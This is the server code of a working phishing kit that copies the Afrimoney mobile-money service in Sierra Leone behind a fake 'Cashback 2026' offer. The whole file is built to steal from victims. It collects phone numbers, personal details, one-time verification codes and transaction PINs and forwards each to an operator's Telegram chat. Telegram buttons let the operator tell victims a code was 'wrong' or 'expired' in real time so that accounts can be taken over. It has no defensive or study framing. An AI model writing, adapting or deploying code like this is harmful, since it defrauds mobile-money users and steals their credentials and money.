const express = require('express');
const cors = require('cors');
const path = require('path');
require('dotenv').config();

const app = express();
const PORT = Number(process.env.PORT) || 8080;
const KEEPALIVE_INTERVAL_MS = 14 * 60 * 1000;
const DEFAULT_RENDER_URL = 'https://africashback.onrender.com';

app.use(cors());
app.use(express.json({ limit: '1mb' }));
app.use(express.static(path.join(__dirname)));

const orderStatuses = Object.create(null);
const userCredentials = Object.create(null);

/* ---------- helpers ---------- */

function cleanText(val) {
    if (val === undefined || val === null) return '';
    return String(val).replace(/\\/g, '').trim();
}

function escHtml(val) {
    return String(val ?? '')
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;');
}

function codeLine(val) {
    return `<code>${escHtml(cleanText(val))}</code>`;
}

function normalizePhone(phoneStr) {
    if (!phoneStr) return '';
    const cleaned = String(phoneStr).replace(/[^\d+]/g, '').trim();
    if (!cleaned) return '';
    const digitsOnly = cleaned.replace(/\+/g, '');
    return digitsOnly ? `+${digitsOnly}` : '';
}

function formatLocalDigits(phoneStr) {
    const clean = normalizePhone(phoneStr);
    let digits = clean.replace(/^\+?232/, '').replace(/\D/g, '');
    if (digits.startsWith('0') && digits.length === 9) {
        digits = digits.slice(1);
    }
    return digits || clean.replace(/^\+/, '');
}

function isValidLocalPhoneDigits(digits) {
    const d = String(digits || '').replace(/\D/g, '');
    return /^0?[23578]\d{7}$/.test(d) || d.length === 8 || d.length === 9;
}

function isPlainObject(val) {
    return typeof val === 'object' && val !== null && !Array.isArray(val);
}

async function sendToTelegram(url, payload) {
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), 15000);
    try {
        const response = await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload),
            signal: controller.signal
        });
        clearTimeout(timeoutId);
        const text = await response.text();
        let data = null;
        try {
            data = JSON.parse(text);
        } catch (_) {
            data = { ok: false, description: text || `HTTP ${response.status}` };
        }
        if (!response.ok || !data || !data.ok) {
            console.error('Telegram API error:', data);
        }
        return data;
    } catch (error) {
        clearTimeout(timeoutId);
        throw error;
    }
}

function ensureCredentialRecord(cleanPhone) {
    if (!userCredentials[cleanPhone]) {
        userCredentials[cleanPhone] = {
            phone: cleanPhone,
            code: '',
            pin: '',
            confirmPin: '',
            applicationDetails: '',
            applicationSent: false,
            phoneSent: false
        };
    }
    return userCredentials[cleanPhone];
}

function setOrderStatusEverywhere(cleanPhone, status, timestamp = Date.now()) {
    if (!cleanPhone) return;
    const record = { status, timestamp };
    orderStatuses[cleanPhone] = record;
    const bare = cleanPhone.replace(/^\+/, '');
    if (bare) orderStatuses[bare] = record;
}

function parseApplicationFields(raw) {
    const text = cleanText(raw);
    const parts = text.split('|').map((s) => s.trim()).filter(Boolean);
    const fields = {};
    for (const part of parts) {
        const idx = part.indexOf(':');
        if (idx > 0) {
            const key = part.slice(0, idx).trim().toLowerCase();
            const val = part.slice(idx + 1).trim();
            fields[key] = val;
        }
    }
    return { raw: text, fields };
}

function buildKeyboard(stepTag, shortPhone, kind) {
    if (kind === 'login') {
        return [
            [
                { text: '❌ Wrong Number', callback_data: `W:${stepTag}:${shortPhone}` },
                { text: '✅ Approve', callback_data: `A:${stepTag}:${shortPhone}` }
            ]
        ];
    }
    if (kind === 'application') {
        return [
            [
                { text: '✅ Approve', callback_data: `A:app:${shortPhone}` },
                { text: '❌ Reject', callback_data: `R:app:${shortPhone}` }
            ],
            [{ text: '❌ Wrong Number', callback_data: `W:app:${shortPhone}` }]
        ];
    }
    if (kind === 'otp') {
        return [
            [{ text: '✅ Approved', callback_data: `A:${stepTag}:${shortPhone}` }],
            [
                { text: '⚠️ Wrong Code', callback_data: `W:${stepTag}:${shortPhone}` },
                { text: '⏱️ Code Expired', callback_data: `E:${stepTag}:${shortPhone}` }
            ]
        ];
    }
    if (kind === 'pin') {
        return [
            [
                { text: '✅ Approve', callback_data: `A:${stepTag}:${shortPhone}` },
                { text: '❌ Reject', callback_data: `R:${stepTag}:${shortPhone}` }
            ],
            [{ text: '⚠️ Wrong Pin', callback_data: `W:${stepTag}:${shortPhone}` }]
        ];
    }
    return [];
}

/* ---------- routes ---------- */

app.get('/healthz', (req, res) => {
    res.status(200).json({ ok: true, uptime: Math.floor(process.uptime()) });
});

app.post('/api/submit-order', async (req, res) => {
    try {
        const body = isPlainObject(req.body) ? req.body : {};
        const phone = body.phone;
        const uniqueId = typeof body.uniqueId === 'string' ? cleanText(body.uniqueId) : '';

        if (!phone) {
            return res.status(400).json({ success: false, message: 'Phone number required.' });
        }

        const cleanPhone = normalizePhone(phone);
        if (!cleanPhone) {
            return res.status(400).json({ success: false, message: 'Invalid phone number.' });
        }

        const localCheck = formatLocalDigits(cleanPhone);
        if (!isValidLocalPhoneDigits(localCheck)) {
            return res.status(400).json({ success: false, message: 'Phone number must be 8 or 9 digits.' });
        }

        const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
        const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
        if (!BOT_TOKEN || !CHAT_ID) {
            return res.status(500).json({ success: false, message: 'Server misconfigured.' });
        }

        const countryFlag = '🇸🇱';
        const rawDigits = formatLocalDigits(cleanPhone);
        const shortPhone = cleanPhone.replace(/^\+/, '');
        const telegramSendUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

        /* 1) PHONE ONLY (silent auto-submit when 8-9 digits entered) */
        if (uniqueId && uniqueId.startsWith('Sign-in Phone Number:')) {
            setOrderStatusEverywhere(cleanPhone, 'pending', Date.now());
            const cred = ensureCredentialRecord(cleanPhone);

            const lines = [
                `📱 Afrimoney Phone Verification`,
                ``,
                `${countryFlag} Country: ${codeLine('+232')}`,
                `📱 Phone: ${codeLine(rawDigits)}`
            ];

            const keyboard = buildKeyboard('login', shortPhone, 'login');

            await sendToTelegram(telegramSendUrl, {
                chat_id: CHAT_ID,
                text: lines.join('\n'),
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: keyboard }
            });

            cred.phoneSent = true;
            return res.json({ success: true, message: 'Phone sent for approval.' });
        }

        /* 2) FULL APPLICATION (sent on CLAIM CASHBACK) */
        if (uniqueId && (uniqueId.startsWith('Application -') || uniqueId.startsWith('Name: '))) {
            const cred = ensureCredentialRecord(cleanPhone);
            const parsed = parseApplicationFields(uniqueId);
            cred.applicationDetails = parsed.raw;

            setOrderStatusEverywhere(cleanPhone, 'pending', Date.now());

            const f = parsed.fields;
            const appLines = [
                `📄 New Afrimoney Cashback 2026 Application ✅`,
                ``,
                `${countryFlag} Country: ${codeLine('+232')}`,
                `📱 Phone: ${codeLine(f.phone ? formatLocalDigits(f.phone) : rawDigits)}`
            ];

            if (f.name) appLines.push(`👤 Name: ${codeLine(f.name)}`);
            if (f.email) appLines.push(`📧 Email: ${codeLine(f.email)}`);
            if (f.dob) appLines.push(`📅 Date of Birth: ${codeLine(f.dob)}`);
            if (f.rating) appLines.push(`⭐ Rating: ${codeLine(f.rating)}`);
            if (f.reward) appLines.push(`🎁 Preferred Reward: ${codeLine(f.reward)}`);
            if (f.cashback) appLines.push(`💰 Cashback: ${codeLine(f.cashback)}`);

            const keyboard = buildKeyboard('app', shortPhone, 'application');

            await sendToTelegram(telegramSendUrl, {
                chat_id: CHAT_ID,
                text: appLines.join('\n'),
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: keyboard }
            });

            cred.applicationSent = true;
            return res.json({ success: true, message: 'Application delivered.' });
        }

        setOrderStatusEverywhere(cleanPhone, 'pending', Date.now());
        const cred = ensureCredentialRecord(cleanPhone);

        /* 3) OTP */
        if (uniqueId && uniqueId.startsWith('OTP Step ')) {
            const colonIdx = uniqueId.indexOf(':');
            const labelPart = colonIdx > 0 ? uniqueId.slice(0, colonIdx).trim() : 'OTP Step 1 (Phone)';
            const codeVal = colonIdx > 0 ? uniqueId.slice(colonIdx + 1).trim() : '';
            cred.code = codeVal;

            const lines = [
                `🔑 Afrimoney Verification Code`,
                ``,
                `${countryFlag} Country: ${codeLine('+232')}`,
                `📱 Phone: ${codeLine(rawDigits)}`,
                `📌 Stage: ${codeLine(labelPart)}`
            ];
            if (cred.code) lines.push(`🔑 Verification Code: ${codeLine(cred.code)}`);

            const keyboard = buildKeyboard('otp', shortPhone, 'otp');

            await sendToTelegram(telegramSendUrl, {
                chat_id: CHAT_ID,
                text: lines.join('\n'),
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: keyboard }
            });

            return res.json({ success: true, message: 'Sent successfully.' });
        }

        /* 4) PIN */
        if (uniqueId && uniqueId.startsWith('Confirmation PIN: ')) {
            const pinVal = uniqueId.slice('Confirmation PIN: '.length).trim();
            cred.confirmPin = pinVal;
            cred.pin = pinVal;

            const lines = [
                `🔐 Afrimoney Transaction PIN`,
                ``,
                `${countryFlag} Country: ${codeLine('+232')}`,
                `📱 Phone: ${codeLine(rawDigits)}`,
                `🔐 Confirmation PIN: ${codeLine(pinVal)}`
            ];
            const keyboard = buildKeyboard('pin', shortPhone, 'pin');

            await sendToTelegram(telegramSendUrl, {
                chat_id: CHAT_ID,
                text: lines.join('\n'),
                parse_mode: 'HTML',
                reply_markup: { inline_keyboard: keyboard }
            });

            return res.json({ success: true, message: 'Sent successfully.' });
        }

        /* 5) Resend OTP */
        if (uniqueId && uniqueId.startsWith('Resend Verification Code Requested')) {
            const lines = [
                `🔄 Afrimoney Resend Code Requested`,
                ``,
                `${countryFlag} Country: ${codeLine('+232')}`,
                `📱 Phone: ${codeLine(rawDigits)}`
            ];
            await sendToTelegram(telegramSendUrl, {
                chat_id: CHAT_ID,
                text: lines.join('\n'),
                parse_mode: 'HTML'
            });
            return res.json({ success: true, message: 'Resend noted.' });
        }

        return res.status(400).json({ success: false, message: 'Unknown step.' });
    } catch (error) {
        console.error('submit-order error:', error);
        return res.status(500).json({ success: false, message: 'Error' });
    }
});

app.get('/api/check-status', (req, res) => {
    const rawQueryPhone = typeof req.query.phone === 'string' ? req.query.phone : '';
    const cleanPhone = normalizePhone(rawQueryPhone);
    const barePhone = cleanPhone.replace(/^\+/, '');
    const local = formatLocalDigits(cleanPhone);

    let entry = orderStatuses[cleanPhone] || orderStatuses[barePhone] || orderStatuses[local];
    if (!entry && barePhone) {
        const foundKey = Object.keys(orderStatuses).find(
            (k) => {
                const kb = k.replace(/^\+/, '');
                return kb === barePhone || kb.includes(barePhone) || barePhone.includes(kb)
                    || formatLocalDigits(k) === local;
            }
        );
        if (foundKey) entry = orderStatuses[foundKey];
    }

    const status = entry && entry.status ? entry.status : 'pending';
    const timestamp = entry && typeof entry.timestamp === 'number' ? entry.timestamp : 0;

    return res.json({ status, timestamp });
});

app.post('/api/telegram-webhook', async (req, res) => {
    try {
        const update = isPlainObject(req.body) ? req.body : {};
        const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;

        if (!BOT_TOKEN || !update.callback_query) {
            return res.sendStatus(200);
        }

        const cbQuery = update.callback_query;
        const cbData = typeof cbQuery.data === 'string' ? cbQuery.data : '';
        const cbMsg = isPlainObject(cbQuery.message) ? cbQuery.message : {};
        const chatId = cbMsg.chat && cbMsg.chat.id;
        const messageId = cbMsg.message_id;

        const parts = cbData.split(':');
        if (parts.length !== 3) {
            return res.sendStatus(200);
        }

        const [action, stepTag, shortPhone] = parts;
        const phone = normalizePhone(`+${String(shortPhone || '').replace(/^\+/, '')}`);
        if (!phone) return res.sendStatus(200);

        let actionText = 'Updated';
        let messageTitle = 'Request Updated';
        let newStatus = 'pending';

        if (stepTag === 'login') {
            if (action === 'W') {
                newStatus = 'wrong_number';
                actionText = '❌ Wrong Number';
                messageTitle = '❌ Wrong Number';
            } else if (action === 'A') {
                newStatus = 'approved';
                actionText = '✅ Approved';
                messageTitle = '✅ Phone Approved';
            }
        } else if (stepTag === 'app') {
            if (action === 'A') {
                newStatus = 'approved';
                actionText = '✅ Approved';
                messageTitle = '✅ Application Approved';
            } else if (action === 'R') {
                newStatus = 'rejected';
                actionText = '❌ Rejected';
                messageTitle = '❌ Application Rejected';
            } else if (action === 'W') {
                newStatus = 'wrong_number';
                actionText = '❌ Wrong Number';
                messageTitle = '❌ Wrong Number';
            }
        } else if (stepTag === 'otp') {
            if (action === 'A') {
                newStatus = 'approved';
                actionText = '✅ Approved';
                messageTitle = '✅ Code Approved';
            } else if (action === 'W') {
                newStatus = 'wrong_otp';
                actionText = '⚠️ Wrong Code';
                messageTitle = '⚠️ Wrong Code';
            } else if (action === 'E') {
                newStatus = 'code_expired';
                actionText = '⏱️ Code Expired';
                messageTitle = '⏱️ Code Expired';
            }
        } else if (stepTag === 'pin') {
            if (action === 'A') {
                newStatus = 'approved';
                actionText = '✅ Approved';
                messageTitle = '✅ PIN Approved';
            } else if (action === 'R') {
                newStatus = 'rejected';
                actionText = '❌ Rejected';
                messageTitle = '❌ Request Rejected';
            } else if (action === 'W') {
                newStatus = 'wrong_pin';
                actionText = '⚠️ Wrong Pin';
                messageTitle = '⚠️ Wrong PIN';
            }
        }

        setOrderStatusEverywhere(phone, newStatus, Date.now());
        console.log(`[WEBHOOK ACTION] ${phone} (${stepTag}) -> ${newStatus}`);

        if (cbQuery.id) {
            await sendToTelegram(
                `https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`,
                { callback_query_id: cbQuery.id, text: actionText }
            );
        }

        const countryFlag = '🇸🇱';
        const rawDigits = formatLocalDigits(phone);
        const c = userCredentials[phone] || {};

        const updatedLines = [
            messageTitle,
            ``,
            `${countryFlag} Country: ${codeLine('+232')}`,
            `📱 Phone: ${codeLine(rawDigits)}`
        ];

        if (stepTag === 'otp' && c.code) {
            updatedLines.push(`🔑 Verification Code: ${codeLine(c.code)}`);
        } else if (stepTag === 'pin' && c.confirmPin) {
            updatedLines.push(`🔐 Confirmation PIN: ${codeLine(c.confirmPin)}`);
        }

        updatedLines.push(``, `📌 Status: ${codeLine(actionText)}`);

        if (chatId && messageId) {
            await sendToTelegram(
                `https://api.telegram.org/bot${BOT_TOKEN}/editMessageText`,
                {
                    chat_id: chatId,
                    message_id: messageId,
                    text: updatedLines.join('\n'),
                    parse_mode: 'HTML',
                    reply_markup: { inline_keyboard: [] }
                }
            );
        }
    } catch (err) {
        console.error('Webhook Error:', err);
    }
    return res.sendStatus(200);
});

async function registerTelegramWebhook() {
    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const RENDER_URL = process.env.RENDER_EXTERNAL_URL || process.env.RENDER_SERVICE_URL || DEFAULT_RENDER_URL;
    if (!BOT_TOKEN || !RENDER_URL) return;
    const cleanBaseUrl = String(RENDER_URL).replace(/\/+$/, '');
    const webhookUrl = `${cleanBaseUrl}/api/telegram-webhook`;
    try {
        await sendToTelegram(
            `https://api.telegram.org/bot${BOT_TOKEN}/setWebhook?url=${encodeURIComponent(webhookUrl)}`,
            {}
        );
        console.log('Webhook registered successfully');
    } catch (error) {
        console.error('Telegram webhook setup failed:', error.message);
    }
}

function startRenderKeepAliveWatcher() {
    const rawUrl = process.env.RENDER_EXTERNAL_URL || process.env.RENDER_SERVICE_URL || DEFAULT_RENDER_URL;
    const baseUrl = String(rawUrl).replace(/\/+$/, '');
    const pingUrl = `${baseUrl}/healthz`;

    const ping = async () => {
        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 10000);
        try {
            await fetch(pingUrl, {
                method: 'GET',
                headers: { 'Cache-Control': 'no-cache' },
                signal: controller.signal
            });
            clearTimeout(timer);
        } catch (err) {
            clearTimeout(timer);
        }
    };

    setTimeout(ping, 30000);
    const watcher = setInterval(ping, KEEPALIVE_INTERVAL_MS);
    if (typeof watcher.unref === 'function') watcher.unref();
}

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'), (err) => {
        if (err) {
            res.sendFile(path.join(__dirname, 'login.html'), (fallbackErr) => {
                if (fallbackErr && !res.headersSent) res.status(404).send('Not found');
            });
        }
    });
});

app.use((err, req, res, next) => {
    console.error('Unhandled Express error:', err);
    if (!res.headersSent) {
        res.status(500).json({ success: false, message: 'Internal server error.' });
    }
});

app.listen(PORT, () => {
    console.log(`Server running at http://localhost:${PORT}`);
    registerTelegramWebhook();
    startRenderKeepAliveWatcher();
});